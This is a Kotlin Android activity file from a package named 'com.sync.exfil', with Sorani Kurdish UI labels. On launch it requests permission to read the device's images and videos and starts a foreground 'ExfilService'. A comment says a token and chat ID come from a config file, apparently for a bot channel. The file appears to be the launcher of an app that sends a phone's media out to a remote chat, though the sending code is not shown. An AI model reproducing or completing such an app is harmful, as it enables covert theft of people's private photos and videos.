// language: Kotlin, file: MainActivity.kt
// دوگمە: دەستپێکردن / وەستان. تۆکن و چات ئاید لە Config.kt ـەوە.
package com.sync.exfil

import android.Manifest
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.view.Gravity
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {

    private lateinit var status: TextView

    private val permLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { _ -> startService() }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 96, 48, 48)
        }

        root.addView(Button(this).apply {
            text = "دەستپێکردن"
            setOnClickListener { requestAndStart() }
        })

        root.addView(Button(this).apply {
            text = "وەستان"
            setOnClickListener {
                startService(Intent(this@MainActivity, ExfilService::class.java).apply {
                    action = ExfilService.ACTION_STOP
                })
                status.text = "وەستێنرا"
            }
        })

        status = TextView(this).apply {
            text = "ئامادە"
            textSize = 14f
            gravity = Gravity.CENTER
            setPadding(0, 32, 0, 0)
        }
        root.addView(status)

        setContentView(root)
        requestAndStart()
    }

    private fun requestAndStart() {
        val list = mutableListOf<String>()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            list += Manifest.permission.READ_MEDIA_IMAGES
            list += Manifest.permission.READ_MEDIA_VIDEO
            list += Manifest.permission.POST_NOTIFICATIONS
        } else {
            list += Manifest.permission.READ_EXTERNAL_STORAGE
        }
        permLauncher.launch(list.toTypedArray())
    }

    private fun startService() {
        val i = Intent(this, ExfilService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i)
        else startService(i)
        status.text = "کار دەکات..."
    }
}
